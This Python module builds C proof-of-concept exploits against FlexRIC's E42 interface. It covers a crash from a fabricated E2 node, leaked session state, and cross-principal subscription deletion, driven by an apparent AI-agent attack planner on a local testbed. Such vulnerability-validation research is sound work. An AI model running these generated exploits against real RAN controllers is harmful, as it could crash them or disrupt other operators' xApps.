"""Generic stateful-session library + E42 protocol FSM (Step 2).

Refactors the per-CVE hand-built harnesses (37226, 37234, MINO) into generic,
candidate-agnostic primitives. The agent plans over the FSM; the scaffold
generates the C code and threads runtime values automatically.

Design
------
1. **Protocol FSM** — E42 state machine with typed transitions + preconditions.
2. **Typed actions** — each action declares its FSM pre/post-states and the
   runtime values it consumes/produces; the C code generator threads variables.
3. **Deterministic planner** — BFS shortest path to any target state.
4. **Session builder** — composes an action sequence into a complete compilable
   C program that links against FlexRIC's libnear_ric.a.

The human supplies the FSM + primitives + probes ONCE (this module). The agent
crafts only the final attack action per candidate. Oracles stay deterministic.

$0 cost — no LLM calls.
"""

from __future__ import annotations

import enum
import textwrap
from collections import deque
from dataclasses import dataclass, field
from typing import Optional


# ---------------------------------------------------------------------------
# 1. Protocol FSM
# ---------------------------------------------------------------------------

class E42State(enum.Enum):
    """States of an E42 xApp session on the iApp."""
    DISCONNECTED = "disconnected"
    CONNECTED = "connected"       # SCTP connected, no E42 setup yet
    ASSOCIATED = "associated"     # E42 Setup done, has xapp_id
    SUBSCRIBED = "subscribed"     # Has ≥1 active subscription (ric_req_id)


@dataclass(frozen=True)
class Transition:
    """One edge in the protocol FSM."""
    name: str
    pre: E42State
    post: E42State
    consumes: tuple[str, ...] = ()
    produces: tuple[str, ...] = ()
    attackable: bool = False
    description: str = ""


# Canonical E42 transitions — reusable across all scenarios.
TRANSITIONS: list[Transition] = [
    Transition(
        "connect", E42State.DISCONNECTED, E42State.CONNECTED,
        produces=("sctp_fd",),
        description="Open SCTP to iApp port 36422",
    ),
    Transition(
        "setup", E42State.CONNECTED, E42State.ASSOCIATED,
        consumes=("sctp_fd",), produces=("xapp_id",),
        description="E42 Setup Request → Response, capture xapp_id",
    ),
    Transition(
        "subscribe", E42State.ASSOCIATED, E42State.SUBSCRIBED,
        consumes=("xapp_id",), produces=("ric_req_id",),
        attackable=True,
        description="E42 RIC Subscription Request",
    ),
    Transition(
        "delete", E42State.SUBSCRIBED, E42State.ASSOCIATED,
        consumes=("xapp_id", "ric_req_id"), attackable=True,
        description="E42 RIC Subscription Delete Request",
    ),
    Transition(
        "disconnect", E42State.CONNECTED, E42State.DISCONNECTED,
        consumes=("sctp_fd",),
        description="Close SCTP connection",
    ),
    Transition(
        "disconnect", E42State.ASSOCIATED, E42State.DISCONNECTED,
        consumes=("sctp_fd",),
        description="Disconnect from associated state (residual path)",
    ),
    Transition(
        "disconnect", E42State.SUBSCRIBED, E42State.DISCONNECTED,
        consumes=("sctp_fd",),
        description="Disconnect while subscribed",
    ),
    Transition(
        "reconnect", E42State.DISCONNECTED, E42State.CONNECTED,
        produces=("sctp_fd",),
        description="Re-open SCTP (new socket, old RIC state may persist)",
    ),
]

# Lookup tables
_TRANS_FROM: dict[E42State, list[Transition]] = {}
for _t in TRANSITIONS:
    _TRANS_FROM.setdefault(_t.pre, []).append(_t)


def plan_to_state(
    target: E42State,
    start: E42State = E42State.DISCONNECTED,
) -> list[Transition]:
    """BFS shortest path from *start* to *target*. Empty if already there."""
    if start == target:
        return []
    queue: deque[tuple[E42State, list[Transition]]] = deque([(start, [])])
    visited: set[E42State] = {start}
    while queue:
        state, path = queue.popleft()
        for t in _TRANS_FROM.get(state, []):
            if t.post in visited:
                continue
            new_path = path + [t]
            if t.post == target:
                return new_path
            visited.add(t.post)
            queue.append((t.post, new_path))
    raise ValueError(f"No FSM path from {start.value} to {target.value}")


def fsm_descriptor() -> dict:
    """Serializable FSM for the agent's prompt context."""
    return {
        "states": [s.value for s in E42State],
        "transitions": [
            {"name": t.name, "from": t.pre.value, "to": t.post.value,
             "consumes": list(t.consumes), "produces": list(t.produces),
             "attackable": t.attackable, "description": t.description}
            for t in TRANSITIONS
        ],
    }


# ---------------------------------------------------------------------------
# 2. Session runtime environment
# ---------------------------------------------------------------------------

@dataclass
class SessionEnv:
    """Runtime values accumulated during one xApp session's C code generation."""
    state: E42State = E42State.DISCONNECTED
    session_id: str = "main"
    var_suffix: str = ""
    # C variable names keyed by logical name + generation counter
    c_vars: dict[str, str] = field(default_factory=dict)
    # How many times each logical name has been assigned (for successive setups)
    _counters: dict[str, int] = field(default_factory=dict)

    def cvar(self, key: str) -> str:
        return self.c_vars[key]

    def set_cvar(self, key: str, cvar: str) -> None:
        self.c_vars[key] = cvar

    def next_cvar(self, key: str) -> str:
        """Allocate the next unique C variable name for *key*.

        First call → ``xapp_id`` (or ``xapp_id_B`` for session B).
        Second call → ``xapp_id2`` (or ``xapp_id2_B``).
        """
        n = self._counters.get(key, 0) + 1
        self._counters[key] = n
        s = self.var_suffix
        name = f"{key}{'' if n == 1 else n}{s}"
        self.set_cvar(key, name)
        return name

    @property
    def all_xapp_ids(self) -> list[str]:
        """Return all xapp_id C variable names allocated so far, in order."""
        out = []
        for i in range(1, self._counters.get("xapp_id", 0) + 1):
            s = self.var_suffix
            out.append(f"xapp_id{'' if i == 1 else i}{s}")
        return out


# ---------------------------------------------------------------------------
# 3. C code generators for each primitive
# ---------------------------------------------------------------------------

C_PREAMBLE = textwrap.dedent("""\
    /* Auto-generated by stateful_session.py — generic E42 session PoC.
     * Links against FlexRIC v2.0.0 libnear_ric.a.
     * Defensive research on the SEC-521 testbed. */
    #include <stdio.h>
    #include <stdlib.h>
    #include <string.h>
    #include <unistd.h>
    #include <arpa/inet.h>
    #include <sys/socket.h>
    #include <netinet/sctp.h>
    #include <errno.h>

    #include "E2AP-PDU.h"
    #include "InitiatingMessage.h"
    #include "SuccessfulOutcome.h"
    #include "ProtocolIE-Field.h"
    #include "RANfunction-Item.h"
    #include "E42setupRequest.h"
    #include "E42setupResponse.h"
    #include "E42RICsubscriptionRequest.h"
    #include "E42RICsubscriptionDeleteRequest.h"
    #include "XAPP-ID.h"
    #include "GlobalE2node-ID.h"
    #include "GlobalE2node-gNB-ID.h"
    #include "RICsubscriptionDetails.h"
    #include "RICaction-ToBeSetup-Item.h"

    #define TARGET_IP   "127.0.0.1"
    #define IAPP_PORT   36422
    #define E2AP_PPID   18

    static int send_pdu(int fd, E2AP_PDU_t *pdu)
    {
        uint8_t buf[8192];
        asn_enc_rval_t er = asn_encode_to_buffer(
            NULL, ATS_ALIGNED_BASIC_PER, &asn_DEF_E2AP_PDU, pdu, buf, sizeof(buf));
        if (er.encoded < 0) {
            fprintf(stderr, "[session] Encode failed: %s\\n",
                    er.failed_type ? er.failed_type->name : "?");
            return -1;
        }
        int ret = sctp_sendmsg(fd, buf, (size_t)er.encoded,
                               NULL, 0, htonl(E2AP_PPID), 0, 0, 0, 0);
        if (ret < 0) { perror("sctp_sendmsg"); return -1; }
        return ret;
    }

    static int recv_pdu(int fd, uint8_t *buf, size_t bufsz)
    {
        struct timeval tv = {5, 0};
        setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));
        struct sctp_sndrcvinfo sinfo;
        int flags = 0;
        return sctp_recvmsg(fd, buf, bufsz, NULL, NULL, &sinfo, &flags);
    }

""")


def _gen_connect(env: SessionEnv) -> str:
    fd = env.next_cvar("sctp_fd")
    env.state = E42State.CONNECTED
    return textwrap.dedent(f"""\
        /* ACTION: connect */
        int {fd};
        {{
            struct sockaddr_in addr;
            {fd} = socket(AF_INET, SOCK_STREAM, IPPROTO_SCTP);
            if ({fd} < 0) {{ perror("socket"); return 1; }}
            memset(&addr, 0, sizeof(addr));
            addr.sin_family = AF_INET;
            addr.sin_port = htons(IAPP_PORT);
            inet_pton(AF_INET, TARGET_IP, &addr.sin_addr);
            if (connect({fd}, (struct sockaddr *)&addr, sizeof(addr)) < 0) {{
                perror("connect"); close({fd}); return 1;
            }}
            printf("[session] Connected to iApp port %d.\\n", IAPP_PORT);
        }}

    """)


def _gen_setup(env: SessionEnv) -> str:
    fd = env.cvar("sctp_fd")
    xv = env.next_cvar("xapp_id")
    env.state = E42State.ASSOCIATED
    return textwrap.dedent(f"""\
        /* ACTION: setup */
        long {xv};
        {{
            E2AP_PDU_t pdu;
            memset(&pdu, 0, sizeof(pdu));
            pdu.present = E2AP_PDU_PR_initiatingMessage;
            pdu.choice.initiatingMessage = calloc(1, sizeof(InitiatingMessage_t));
            InitiatingMessage_t *im = pdu.choice.initiatingMessage;
            im->procedureCode = 14;
            im->criticality = 0;
            im->value.present = InitiatingMessage__value_PR_E42setupRequest;

            E42setupRequest_t *req = &im->value.choice.E42setupRequest;
            E42setupRequestIEs_t *ie_rf = calloc(1, sizeof(*ie_rf));
            ie_rf->id = 10; ie_rf->criticality = 0;
            ie_rf->value.present = E42setupRequestIEs__value_PR_RANfunctions_List;

            RANfunction_ItemIEs_t *rf = calloc(1, sizeof(*rf));
            rf->id = 8; rf->criticality = 0;
            rf->value.present = RANfunction_ItemIEs__value_PR_RANfunction_Item;
            rf->value.choice.RANfunction_Item.ranFunctionID = 148;
            rf->value.choice.RANfunction_Item.ranFunctionRevision = 0;
            const char *oid = "1.3.6.1.4.1.53148.1.2.2.2";
            rf->value.choice.RANfunction_Item.ranFunctionOID.buf = (uint8_t *)strdup(oid);
            rf->value.choice.RANfunction_Item.ranFunctionOID.size = strlen(oid);
            rf->value.choice.RANfunction_Item.ranFunctionDefinition.buf = calloc(1, 1);
            rf->value.choice.RANfunction_Item.ranFunctionDefinition.buf[0] = 0;
            rf->value.choice.RANfunction_Item.ranFunctionDefinition.size = 1;
            ASN_SEQUENCE_ADD(&ie_rf->value.choice.RANfunctions_List.list, rf);
            ASN_SEQUENCE_ADD(&req->protocolIEs.list, ie_rf);

            if (send_pdu({fd}, &pdu) <= 0) {{
                ASN_STRUCT_FREE_CONTENTS_ONLY(asn_DEF_E2AP_PDU, &pdu);
                printf("[session] E42 Setup send failed.\\n"); return 1;
            }}
            ASN_STRUCT_FREE_CONTENTS_ONLY(asn_DEF_E2AP_PDU, &pdu);

            usleep(2000000);
            uint8_t rbuf[8192];
            int rlen = recv_pdu({fd}, rbuf, sizeof(rbuf));
            if (rlen <= 0) {{ printf("[session] No E42 Setup Response.\\n"); return 1; }}

            E2AP_PDU_t *resp_pdu = NULL;
            asn_dec_rval_t rv = asn_decode(NULL, ATS_ALIGNED_BASIC_PER,
                &asn_DEF_E2AP_PDU, (void **)&resp_pdu, rbuf, rlen);
            {xv} = -1;
            if (rv.code == RC_OK && resp_pdu &&
                resp_pdu->present == E2AP_PDU_PR_successfulOutcome) {{
                SuccessfulOutcome_t *so = resp_pdu->choice.successfulOutcome;
                if (so->procedureCode == 14) {{
                    E42setupResponse_t *sr = &so->value.choice.E42setupResponse;
                    for (int i = 0; i < sr->protocolIEs.list.count; i++) {{
                        E42setupResponseIEs_t *ie =
                            (E42setupResponseIEs_t *)sr->protocolIEs.list.array[i];
                        if (ie->id == 62) {{ {xv} = ie->value.choice.XAPP_ID; break; }}
                    }}
                }}
            }}
            if (resp_pdu) ASN_STRUCT_FREE(asn_DEF_E2AP_PDU, resp_pdu);
            if ({xv} < 0) {{ printf("[session] Failed to parse xapp_id.\\n"); return 1; }}
            printf("[session] E42 Setup OK, xapp_id = %ld\\n", {xv});
        }}

    """)


def _gen_subscribe(env: SessionEnv, *,
                   e2_node_valid: bool = True,
                   e2_node_nb_id: int = -1,
                   ran_func_id: int = 148) -> str:
    fd = env.cvar("sctp_fd")
    xapp = env.cvar("xapp_id")
    rr = env.next_cvar("ric_req_id")
    env.state = E42State.SUBSCRIBED

    if e2_node_valid:
        node_block = textwrap.dedent("""\
            /* GlobalE2node-ID: emulator agent (PLMN=50501) */
            gid->present = GlobalE2node_ID_PR_gNB;
            gid->choice.gNB = calloc(1, sizeof(GlobalE2node_gNB_ID_t));
            gid->choice.gNB->global_gNB_ID.plmn_id.buf = calloc(3, 1);
            gid->choice.gNB->global_gNB_ID.plmn_id.size = 3;
            gid->choice.gNB->global_gNB_ID.plmn_id.buf[0] = 0x05;
            gid->choice.gNB->global_gNB_ID.plmn_id.buf[1] = 0xf5;
            gid->choice.gNB->global_gNB_ID.plmn_id.buf[2] = 0x01;
            gid->choice.gNB->global_gNB_ID.gnb_id.present = GNB_ID_Choice_PR_gnb_ID;
            gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.buf = calloc(4, 1);
            gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.size = 4;
            gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.bits_unused = 4;
            gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.buf[0] = 0x00;
            gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.buf[1] = 0x00;
            gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.buf[2] = 0x00;
            gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.buf[3] = 0x10;""")
    else:
        nb_id = e2_node_nb_id if e2_node_nb_id >= 0 else 99999
        node_block = textwrap.dedent(f"""\
            /* GlobalE2node-ID: FABRICATED (non-existent) */
            gid->present = GlobalE2node_ID_PR_gNB;
            gid->choice.gNB = calloc(1, sizeof(GlobalE2node_gNB_ID_t));
            gid->choice.gNB->global_gNB_ID.plmn_id.buf = calloc(3, 1);
            gid->choice.gNB->global_gNB_ID.plmn_id.size = 3;
            gid->choice.gNB->global_gNB_ID.plmn_id.buf[0] = 0x99;
            gid->choice.gNB->global_gNB_ID.plmn_id.buf[1] = 0xf9;
            gid->choice.gNB->global_gNB_ID.plmn_id.buf[2] = 0x99;
            gid->choice.gNB->global_gNB_ID.gnb_id.present = GNB_ID_Choice_PR_gnb_ID;
            gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.buf = calloc(4, 1);
            gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.size = 4;
            gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.bits_unused = 4;
            /* NB_ID={nb_id} → non-existent node */
            uint32_t nbid = {nb_id};
            gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.buf[0] = (nbid >> 20) & 0xFF;
            gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.buf[1] = (nbid >> 12) & 0xFF;
            gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.buf[2] = (nbid >> 4) & 0xFF;
            gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.buf[3] = (nbid << 4) & 0xF0;""")

    return textwrap.dedent(f"""\
        /* ACTION: subscribe */
        long {rr} = 1;
        {{
            E2AP_PDU_t pdu;
            memset(&pdu, 0, sizeof(pdu));
            pdu.present = E2AP_PDU_PR_initiatingMessage;
            pdu.choice.initiatingMessage = calloc(1, sizeof(InitiatingMessage_t));
            InitiatingMessage_t *im = pdu.choice.initiatingMessage;
            im->procedureCode = 15;
            im->criticality = 0;
            im->value.present = InitiatingMessage__value_PR_E42RICsubscriptionRequest;
            E42RICsubscriptionRequest_t *out = &im->value.choice.E42RICsubscriptionRequest;

            E42RICsubscriptionRequest_IEs_t *ie_xapp = calloc(1, sizeof(*ie_xapp));
            ie_xapp->id = 62; ie_xapp->criticality = 0;
            ie_xapp->value.present = E42RICsubscriptionRequest_IEs__value_PR_XAPP_ID;
            ie_xapp->value.choice.XAPP_ID = {xapp};
            ASN_SEQUENCE_ADD(&out->protocolIEs.list, ie_xapp);

            E42RICsubscriptionRequest_IEs_t *ie_node = calloc(1, sizeof(*ie_node));
            ie_node->id = 3; ie_node->criticality = 0;
            ie_node->value.present = E42RICsubscriptionRequest_IEs__value_PR_GlobalE2node_ID;
            GlobalE2node_ID_t *gid = &ie_node->value.choice.GlobalE2node_ID;
    {textwrap.indent(node_block, '        ')}
            ASN_SEQUENCE_ADD(&out->protocolIEs.list, ie_node);

            E42RICsubscriptionRequest_IEs_t *ie_ric = calloc(1, sizeof(*ie_ric));
            ie_ric->id = 29; ie_ric->criticality = 0;
            ie_ric->value.present = E42RICsubscriptionRequest_IEs__value_PR_RICrequestID;
            ie_ric->value.choice.RICrequestID.ricRequestorID = {rr};
            ie_ric->value.choice.RICrequestID.ricInstanceID = 0;
            ASN_SEQUENCE_ADD(&out->protocolIEs.list, ie_ric);

            E42RICsubscriptionRequest_IEs_t *ie_ran = calloc(1, sizeof(*ie_ran));
            ie_ran->id = 5; ie_ran->criticality = 0;
            ie_ran->value.present = E42RICsubscriptionRequest_IEs__value_PR_RANfunctionID;
            ie_ran->value.choice.RANfunctionID = {ran_func_id};
            ASN_SEQUENCE_ADD(&out->protocolIEs.list, ie_ran);

            E42RICsubscriptionRequest_IEs_t *ie_det = calloc(1, sizeof(*ie_det));
            ie_det->id = 30; ie_det->criticality = 0;
            ie_det->value.present = E42RICsubscriptionRequest_IEs__value_PR_RICsubscriptionDetails;
            ie_det->value.choice.RICsubscriptionDetails.ricEventTriggerDefinition.buf = calloc(1, 1);
            ie_det->value.choice.RICsubscriptionDetails.ricEventTriggerDefinition.buf[0] = 0x00;
            ie_det->value.choice.RICsubscriptionDetails.ricEventTriggerDefinition.size = 1;
            RICaction_ToBeSetup_ItemIEs_t *act = calloc(1, sizeof(*act));
            act->id = 19; act->criticality = 0;
            act->value.present = RICaction_ToBeSetup_ItemIEs__value_PR_RICaction_ToBeSetup_Item;
            act->value.choice.RICaction_ToBeSetup_Item.ricActionID = 0;
            act->value.choice.RICaction_ToBeSetup_Item.ricActionType = 0;
            ASN_SEQUENCE_ADD(&ie_det->value.choice.RICsubscriptionDetails.ricAction_ToBeSetup_List.list, act);
            ASN_SEQUENCE_ADD(&out->protocolIEs.list, ie_det);

            if (send_pdu({fd}, &pdu) <= 0) printf("[session] Subscribe send failed.\\n");
            ASN_STRUCT_FREE_CONTENTS_ONLY(asn_DEF_E2AP_PDU, &pdu);
            printf("[session] Subscription sent (ric_req=%ld, func={ran_func_id}).\\n", {rr});
        }}
        usleep(2000000);

    """)


def _gen_disconnect(env: SessionEnv, *, abrupt: bool = True) -> str:
    fd = env.cvar("sctp_fd")
    env.state = E42State.DISCONNECTED
    verb = "abrupt close" if abrupt else "graceful shutdown"
    shut = "" if abrupt else f"shutdown({fd}, SHUT_RDWR);\n    "
    return textwrap.dedent(f"""\
        /* ACTION: disconnect ({verb}) */
        {shut}close({fd});
        printf("[session] Disconnected ({verb}).\\n");
        usleep(1000000);

    """)


def _gen_delete(env: SessionEnv, *,
                target_ric_req: str = "",
                ran_func_id: int = 148) -> str:
    """Generate C code for E42 RIC Subscription Delete Request.

    Args:
        target_ric_req: C expression for the ric_req_id to delete. Defaults to
            the env's own ``ric_req_id`` variable (normal case). For cross-
            principal attacks the caller may pass a literal or another session's
            variable — the iApp's flawed ownership check does not verify the
            (xapp_id, ric_req_id) binding.
        ran_func_id: RAN function ID (default 148 = KPM).
    """
    fd = env.cvar("sctp_fd")
    xapp = env.cvar("xapp_id")
    rr = target_ric_req if target_ric_req else env.cvar("ric_req_id")
    env.state = E42State.ASSOCIATED
    return textwrap.dedent(f"""\
        /* ACTION: delete (E42 RIC Subscription Delete Request, proc=16) */
        {{
            E2AP_PDU_t pdu;
            memset(&pdu, 0, sizeof(pdu));
            pdu.present = E2AP_PDU_PR_initiatingMessage;
            pdu.choice.initiatingMessage = calloc(1, sizeof(InitiatingMessage_t));
            InitiatingMessage_t *im = pdu.choice.initiatingMessage;
            im->procedureCode = 16;
            im->criticality = 0;
            im->value.present = InitiatingMessage__value_PR_E42RICsubscriptionDeleteRequest;
            E42RICsubscriptionDeleteRequest_t *out = &im->value.choice.E42RICsubscriptionDeleteRequest;

            E42RICsubscriptionDeleteRequest_IEs_t *ie_xapp = calloc(1, sizeof(*ie_xapp));
            ie_xapp->id = 62; ie_xapp->criticality = 0;
            ie_xapp->value.present = E42RICsubscriptionDeleteRequest_IEs__value_PR_XAPP_ID;
            ie_xapp->value.choice.XAPP_ID = {xapp};
            ASN_SEQUENCE_ADD(&out->protocolIEs.list, ie_xapp);

            E42RICsubscriptionDeleteRequest_IEs_t *ie_ric = calloc(1, sizeof(*ie_ric));
            ie_ric->id = 29; ie_ric->criticality = 0;
            ie_ric->value.present = E42RICsubscriptionDeleteRequest_IEs__value_PR_RICrequestID;
            ie_ric->value.choice.RICrequestID.ricRequestorID = {rr};
            ie_ric->value.choice.RICrequestID.ricInstanceID = 0;
            ASN_SEQUENCE_ADD(&out->protocolIEs.list, ie_ric);

            E42RICsubscriptionDeleteRequest_IEs_t *ie_ran = calloc(1, sizeof(*ie_ran));
            ie_ran->id = 5; ie_ran->criticality = 0;
            ie_ran->value.present = E42RICsubscriptionDeleteRequest_IEs__value_PR_RANfunctionID;
            ie_ran->value.choice.RANfunctionID = {ran_func_id};
            ASN_SEQUENCE_ADD(&out->protocolIEs.list, ie_ran);

            if (send_pdu({fd}, &pdu) <= 0) printf("[session] Delete send failed.\\n");
            ASN_STRUCT_FREE_CONTENTS_ONLY(asn_DEF_E2AP_PDU, &pdu);
            printf("[session] Subscription delete sent (xapp=%ld, ric_req={rr}, func={ran_func_id}).\\n", (long){xapp});
        }}
        usleep(2000000);

    """)


def _gen_reconnect(env: SessionEnv) -> str:
    code = _gen_connect(env)
    return code.replace("/* ACTION: connect */", "/* ACTION: reconnect */")


def _gen_sleep(env: SessionEnv, *, seconds: float = 1.0) -> str:
    us = int(seconds * 1_000_000)
    return f"usleep({us}); /* wait {seconds}s */\n\n"


# Map action names → generators
_GENERATORS = {
    "connect": lambda env, **kw: _gen_connect(env),
    "setup": lambda env, **kw: _gen_setup(env),
    "subscribe": _gen_subscribe,
    "delete": _gen_delete,
    "disconnect": _gen_disconnect,
    "reconnect": lambda env, **kw: _gen_reconnect(env),
    "sleep": _gen_sleep,
}


# ---------------------------------------------------------------------------
# 4. Scenario descriptors
# ---------------------------------------------------------------------------

@dataclass
class ScenarioStep:
    """One step in a scenario."""
    action: str                     # connect | setup | subscribe | disconnect | reconnect | sleep | custom
    params: dict = field(default_factory=dict)
    custom_c: str = ""              # raw C for action="custom"
    session: str = "main"           # multi-principal: which session
    description: str = ""


@dataclass
class AttackScenario:
    """A complete attack scenario composed from generic primitives."""
    name: str
    description: str
    steps: list[ScenarioStep]
    oracle: str = "crash"           # crash | measurement | noninterference
    need_agent: bool = True
    needs_victim: bool = False      # MINO: start victim xApp as background process
    victim_duration: int = 35       # victim xApp run duration (seconds)
    # Optional check block: C code appended after all steps.
    # May reference any C variable the steps produced.
    check_c: str = ""


# Pre-built scenario templates for the validation targets
SCENARIO_37226 = AttackScenario(
    name="37226_nonexistent_e2_node",
    description="Crash on subscription with non-existent E2 node",
    oracle="crash",
    need_agent=True,
    steps=[
        ScenarioStep("connect", description="Open SCTP to iApp"),
        ScenarioStep("setup", description="Register as xApp, get xapp_id"),
        ScenarioStep("subscribe", params={"e2_node_valid": False},
                     description="Subscribe with fabricated E2 node → assert crash"),
    ],
    check_c=textwrap.dedent("""\
        /* Wait for potential crash, then try to read a response */
        usleep(3000000);
        {
            uint8_t rbuf[8192];
            int rlen = recv_pdu(sctp_fd, rbuf, sizeof(rbuf));
            if (rlen > 0)
                printf("[check] Got %d bytes response (RIC may still be alive).\\n", rlen);
            else
                printf("[check] No response (RIC likely crashed on assert).\\n");
        }
    """),
)

SCENARIO_37234 = AttackScenario(
    name="37234_residual_state",
    description="Residual state after abrupt disconnect (xapp_id leak)",
    oracle="measurement",
    need_agent=True,
    steps=[
        ScenarioStep("connect", description="Session 1: connect"),
        ScenarioStep("setup", description="Session 1: get xapp_id=N"),
        ScenarioStep("disconnect", params={"abrupt": True},
                     description="Session 1: abrupt close (no cleanup)"),
        ScenarioStep("reconnect", description="Session 2: new SCTP socket"),
        ScenarioStep("setup", description="Session 2: get xapp_id=N+1"),
    ],
    check_c=textwrap.dedent("""\
        /* Residual-state check: compare the two xapp_ids */
        printf("[check] Session 1 xapp_id = %ld\\n", xapp_id);
        printf("[check] Session 2 xapp_id = %ld\\n", xapp_id2);
        if (xapp_id2 > xapp_id) {
            printf("@@CONFIRMED residual: xapp_id %ld -> %ld (old state not reclaimed)@@\\n",
                   xapp_id, xapp_id2);
        } else if (xapp_id2 == xapp_id) {
            printf("@@NOT_CONFIRMED: xapp_id reused (%ld) — iApp may have cleaned up@@\\n",
                   xapp_id);
        } else {
            printf("@@NOT_CONFIRMED: unexpected xapp_id2=%ld < xapp_id=%ld@@\\n",
                   xapp_id2, xapp_id);
        }
    """),
)

SCENARIO_37233 = AttackScenario(
    name="37233_cross_principal_delete",
    description="Cross-principal authorization bypass via abrupt disconnect cleanup",
    oracle="noninterference",
    need_agent=True,
    needs_victim=True,
    victim_duration=35,
    steps=[
        ScenarioStep("connect", description="Attacker: open SCTP to iApp"),
        ScenarioStep("setup", description="Attacker: register as xApp, get xapp_id"),
        ScenarioStep("subscribe", params={"e2_node_valid": True},
                     description="Attacker: subscribe with ric_req=1 (same as victim)"),
        ScenarioStep("sleep", params={"seconds": 2.0},
                     description="Wait for subscription to establish"),
        ScenarioStep("disconnect", params={"abrupt": True},
                     description="Attacker: abrupt disconnect triggers cleanup bug"),
    ],
    check_c=textwrap.dedent("""\
        printf("@@ATTACKER_COMPLETE xapp=%ld ric_req=%ld@@\\n",
               xapp_id, ric_req_id);
    """),
)

SCENARIO_37233_EXPLICIT = AttackScenario(
    name="37233_explicit_delete",
    description="Cross-principal authorization bypass via explicit delete request",
    oracle="noninterference",
    need_agent=True,
    needs_victim=True,
    victim_duration=35,
    steps=[
        ScenarioStep("connect", description="Attacker: open SCTP to iApp"),
        ScenarioStep("setup", description="Attacker: register as xApp, get xapp_id"),
        ScenarioStep("subscribe", params={"e2_node_valid": True},
                     description="Attacker: subscribe with ric_req=1 (same as victim)"),
        ScenarioStep("sleep", params={"seconds": 2.0},
                     description="Wait for subscription to establish"),
        ScenarioStep("delete",
                     description="Attacker: explicit delete ric_req=1 (second path)"),
        ScenarioStep("sleep", params={"seconds": 1.0},
                     description="Wait for delete to propagate"),
        ScenarioStep("disconnect", params={"abrupt": False},
                     description="Attacker: graceful disconnect"),
    ],
    check_c=textwrap.dedent("""\
        printf("@@ATTACKER_COMPLETE xapp=%ld ric_req=%ld@@\\n",
               xapp_id, ric_req_id);
    """),
)


# ---------------------------------------------------------------------------
# 5. Session builder → compilable C
# ---------------------------------------------------------------------------

class SessionBuilder:
    """Compose an AttackScenario into a complete C program."""

    def __init__(self) -> None:
        self.envs: dict[str, SessionEnv] = {}

    def _env(self, session_id: str) -> SessionEnv:
        if session_id not in self.envs:
            suffix = "" if session_id == "main" else f"_{session_id}"
            self.envs[session_id] = SessionEnv(
                session_id=session_id, var_suffix=suffix,
            )
        return self.envs[session_id]

    def build(self, scenario: AttackScenario) -> str:
        self.envs.clear()
        blocks: list[str] = []

        for i, step in enumerate(scenario.steps, 1):
            env = self._env(step.session)
            header = (
                f'printf("[session] Step {i}/{len(scenario.steps)}: '
                f'{step.description}\\n");\n'
            )
            if step.action == "custom":
                blocks.append(header + step.custom_c + "\n")
            else:
                gen = _GENERATORS.get(step.action)
                if gen is None:
                    raise ValueError(f"Unknown action: {step.action}")
                blocks.append(header + gen(env, **step.params))

        body = "\n".join(blocks)

        # Cleanup: close any fd still open
        cleanup = []
        for env in self.envs.values():
            if env.state != E42State.DISCONNECTED and "sctp_fd" in env.c_vars:
                cleanup.append(f"    close({env.cvar('sctp_fd')});")

        check = textwrap.indent(scenario.check_c, "    ") if scenario.check_c else ""

        return C_PREAMBLE + textwrap.dedent(f"""\
            int main(void)
            {{
                setbuf(stdout, NULL);
                printf("[session] Scenario: {scenario.name}\\n");
                printf("[session] {scenario.description}\\n\\n");

            {textwrap.indent(body, '    ')}
            {check}
                printf("\\n[session] Scenario complete.\\n");
            {chr(10).join(cleanup)}
                return 0;
            }}
        """)


# ---------------------------------------------------------------------------
# 6. Convenience API
# ---------------------------------------------------------------------------

def build_scenario(scenario: AttackScenario) -> str:
    """Build a complete C PoC from an AttackScenario."""
    return SessionBuilder().build(scenario)


def build_37226() -> str:
    """CVE-37226 PoC via the generic session library."""
    return build_scenario(SCENARIO_37226)


def build_37234() -> str:
    """CVE-37234 PoC via the generic session library."""
    return build_scenario(SCENARIO_37234)


def build_37233() -> str:
    """CVE-37233 attacker PoC via the generic session library.

    Returns only the attacker's C code (connect→setup→subscribe→delete).
    The victim xApp (KPM monitor) and differential measurement are handled
    by the MINO orchestration layer in run_scenario / run_mino.
    """
    return build_scenario(SCENARIO_37233)


def plan_and_build(
    target_state: E42State,
    attack_step: ScenarioStep,
    *,
    name: str = "agent_generated",
    description: str = "Agent-generated attack scenario",
    oracle: str = "crash",
    need_agent: bool = True,
    check_c: str = "",
) -> str:
    """Plan prereqs to *target_state*, append *attack_step*, return C source.

    Primary API for the agent: name the target state and the attack; the
    scaffold fills in prerequisites automatically.
    """
    path = plan_to_state(target_state)
    prereqs = [
        ScenarioStep(action=t.name, description=t.description)
        for t in path
    ]
    scenario = AttackScenario(
        name=name, description=description,
        steps=prereqs + [attack_step],
        oracle=oracle, need_agent=need_agent, check_c=check_c,
    )
    return build_scenario(scenario)
